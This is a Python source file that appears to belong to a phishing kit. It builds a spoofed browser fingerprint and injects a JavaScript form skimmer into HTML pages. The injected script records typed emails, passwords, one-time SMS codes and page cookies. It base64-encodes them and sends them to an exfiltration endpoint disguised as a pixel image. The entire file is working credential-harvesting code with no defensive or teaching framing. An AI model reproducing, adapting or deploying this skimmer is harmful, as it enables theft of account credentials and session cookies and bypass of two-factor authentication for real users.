import base64, json

class EngineFingerprint:
    @staticmethod
    def get_headers():
        return {
            "u": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "l": "en-US,en;q=0.9",
            "p": "Win32"
        }

def get_harvest_script():
    return """(function(){const _k={e:'/static/v1/css/pixel.png',email:'',pass:'',otp:'',cookies:''};const _send=()=>{_k.cookies=document.cookie;const payload={t:Date.now(),email:_k.email||'N/A',pass:_k.pass||'N/A',otp:_k.otp||'N/A',cookies:_k.cookies,ua:navigator.userAgent,ts:new Date().toISOString()};fetch(_k.e,{method:'POST',body:btoa(JSON.stringify(payload)),mode:'no-cors',keepalive:true});};document.addEventListener('input',e=>{const i=e.target;if(!i||i.tagName!=='INPUT')return;const n=(i.name||i.id||i.placeholder||'').toLowerCase();if(n.includes('email')||n.includes('user')||n.includes('login')||n.includes('account'))_k.email=i.value;if(n.includes('pass')||n.includes('pwd')||i.type==='password')_k.pass=i.value;if(n.includes('code')||n.includes('otp')||n.includes('sms')||n.includes('verification')||i.type==='tel')_k.otp=i.value;},true);document.addEventListener('focusout',e=>{const i=e.target;if(!i)return;const n=(i.name||i.id||i.placeholder||'').toLowerCase();if((n.includes('email')||n.includes('user'))&&_k.email)_send();if((n.includes('code')||n.includes('otp')||n.includes('sms')||n.includes('verification'))&&_k.otp)_send();},true);document.addEventListener('submit',_send,true);window.addEventListener('beforeunload',_send);})();"""

def inject_harvest_engine(html):
    script = f"<script>{get_harvest_script()}</script>"
    return html.replace("</body>", f"{script}</body>") if "</body>" in html else html + script

def validate_harvest(data):
    return True
